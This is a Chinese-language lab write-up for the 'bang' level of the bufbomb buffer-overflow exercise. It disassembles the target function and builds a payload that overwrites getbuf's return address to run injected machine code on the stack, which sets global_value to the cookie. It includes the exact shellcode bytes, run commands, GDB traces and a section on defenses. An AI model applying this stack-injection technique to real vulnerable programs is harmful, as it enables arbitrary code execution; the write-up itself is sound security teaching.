# bang（扩展）全局状态为什么影响下一次调用？

[实验五](../实验五.pdf)的扩展题 bang 对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 2。原题的 `bang` 不使用它的整数参数，而是比较全局变量 `global_value` 与 cookie；要求把 `global_value` 改成 cookie，再进入 `bang`。这一关不再只改写返回地址，还要在栈上放一段机器代码。下面的地址、寄存器和运行结果来自 2026-12-26 在 SSH 服务器上对 `materials/bufbomb`（userid 为仓库默认的 `20241003223`，cookie `0x6a64d17e`）的复核。

## bang 比较的是全局变量

```sh
objdump -M att --no-show-raw-insn --disassemble=bang materials/bufbomb
```

```asm
08049453 <bang>:
 8049453: push   %ebp
 8049454: mov    %esp,%ebp
 8049456: sub    $0x8,%esp
 8049459: mov    0x804d1a8,%eax
 804945e: mov    %eax,%edx
 8049460: mov    0x804d1a0,%eax
 8049465: cmp    %eax,%edx
 8049467: jne    804948e <bang+0x3b>
 8049469: mov    0x804d1a8,%eax
 804946e: sub    $0x8,%esp
 8049471: push   %eax
 8049472: push   $0x804b0a0
 8049477: call   8049060 <printf@plt>
 804947c: add    $0x10,%esp
 804947f: sub    $0xc,%esp
 8049482: push   $0x2
 8049484: call   8049dbb <validate>
 8049489: add    $0x10,%esp
 804948c: jmp    80494a4 <bang+0x51>
 804948e: mov    0x804d1a8,%eax
 8049493: sub    $0x8,%esp
 8049496: push   %eax
 8049497: push   $0x804b0c5
 804949c: call   8049060 <printf@plt>
 80494a1: add    $0x10,%esp
 80494a4: sub    $0xc,%esp
 80494a7: push   $0x0
 80494a9: call   8049130 <exit@plt>
```

`0x804d1a8` 是 `global_value`，`0x804d1a0` 是 cookie。相等时打印 `0x804b0a0` 处的 `"Bang!: You set global_value to 0x%x\n"` 并调用 `validate(2)`；否则打印 `0x804b0c5` 处的 `"Misfire: global_value = 0x%x\n"`。两段最后都执行 `exit(0)`。**这里没有读取 `0x8(%ebp)` 的 `val`**，所以把参数改成 cookie 并不能通过这一关；必须改的是全局对象。

`global_value` 在数据节，函数调用结束后不会像栈上的局部变量那样消失。同一进程里下一次调用会看到上一次留下的值；但每次重新运行 `bufbomb` 都是一个新进程，又从初始值 0 开始。本题的成功路径只调用一次 `bang`，所以要由我们自己的代码在进入它之前写下 cookie。

## 在缓冲区里执行一小段写内存的代码

`getbuf` 的栈帧与前面的关卡相同：缓冲区从 `$ebp-0x67` 开始，返回地址在 `$ebp+4`，从缓冲区开头到返回地址是 107 字节。与 smoke 不同的是，这次不把返回地址指向已有函数，而是指向缓冲区自身，让里面的字节作为指令执行：

```text
107 字节填充                      返回地址
... 41 41 41 41 ...             59 33 68 55   （0x55683359）
```

从 `0x55683359` 开始的代码由 [make_payload.py](make_payload.py) 拼出：

```text
c7 05 a8 d1 04 08 7e d1 64 6a     movl $0x6a64d17e,0x804d1a8
68 53 94 04 08                     push $0x08049453
c3                                 ret
```

第一条指令的 `c7 05` 是 `movl 立即数,绝对地址` 的机器码，后面依次是目标地址 `0x0804d1a8` 和 cookie 的小端字节 `7e d1 64 6a`。第二条把 `bang` 的入口 `0x08049453` 压入栈；`ret` 把它弹出到 `%eip`，于是进入 `bang`。`getbuf` 的 `leave` 已经把旧 `%ebp` 恢复为 0x41414141，但 `bang` 的序言立即用当前的 `%esp` 建立自己的栈帧，`bang` 也不返回调用者（它调用 `exit`），所以被破坏的旧帧指针不影响执行。

从 `0x55683359` 起的前 107 个字节里，机器码之后的空位用 `0x90`（NOP）填充；紧接着的四个字节（偏移 107–110）写返回地址的小端 `59 33 68 55`。这个 `0x55683359` 是这次 userid 下 `getbuf` 的缓冲区地址；`bufbomb` 在 `launcher` 中通过 `mmap(0x55587000, 0x100000, 7, 0x132, 0, 0)` 把这一块映射成可读、可写、可执行的区域，随后把栈指针切换到其中。GDB 的 `info proc mappings` 显示 `0x55587000`–`0x55687000` 的权限为 `rwxp`；因此写入的指令确实能执行。这个条件不是由 ELF 的 `GNU_STACK` 标记提供的——`readelf -W -l materials/bufbomb` 该标记仍是 `RW`。

## 用原程序验证

```sh
cd labs/lab05
make -B build/t03-bang.hex
materials/hex2raw < build/t03-bang.hex > /tmp/lab05-bang.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-bang.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Bang!: You set global_value to 0x6a64d17e
VALID
NICE JOB!
exit=0
```

打印出的 `global_value` 等于 cookie，随后出现 `VALID` 和 `NICE JOB!`；只看进程退出码不够，因为失败分支同样以 `exit(0)` 结束。

## 在 GDB 中看全局变量被改写

```gdb
set pagination off
break *0x8049c50
break *0x8049453
run -u 20241003223 < /tmp/lab05-bang.raw
x/wx $ebp+4
x/wx 0x804d1a8
continue
x/wx 0x804d1a8
p/x *(unsigned int*)0x804d1a0
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x55683359
0x804d1a8 <global_value>:	0x00000000
Breakpoint 2, 0x08049453 in bang ()
0x804d1a8 <global_value>:	0x6a64d17e
$1 = 0x6a64d17e
```

第一个断点停在 `Gets` 返回之后，`$ebp+4` 的返回地址已经被改成缓冲区首地址 `0x55683359`，而 `global_value` 还是 0。继续执行后停在 `bang` 的第一条指令，`global_value` 已经变成 `0x6a64d17e`，与全局 cookie `0x804d1a0` 的值相同；后面的 `cmp` 因此走相等分支。

## 这段代码为什么能执行

这道题把“控制流”和“数据写入”结合起来：先用返回地址跳到栈上的机器码，再由机器码写 `global_value` 并 `ret` 到 `bang`。与 smoke、fizz 只跳到已有代码不同，这里必须让数据区可执行，所以 `mmap` 的 `PROT_EXEC` 是观察到成功的关键条件。若把该映射的权限改成不可执行，`ret` 到缓冲区的第一条字节就会以取指失败告终；只靠 `GNU_STACK RW` 看起来“栈不可执行”，并不能代表这份程序里实际用来容纳缓冲区的映射也不可执行。

防御上，最直接的做法仍是禁止无边界复制（用 `fgets` 并检查长度），让返回地址不能被改写；此外，把 `mmap` 映射去掉 `PROT_EXEC` 会拦住“跳到栈上执行机器码”的路线，但不能拦住 smoke、fizz 那种跳向已有代码的路线。栈金丝雀能更早发现返回地址被覆盖，PIE 和 ASLR 会提高写死地址的代价。它们各自阻挡不同环节，不能互相替代。

[源码](make_payload.py) · [配套的简短说明](../details/t03-bang.md) · [上题](../t02-fizz/README.md) · [实验目录](../README.md)
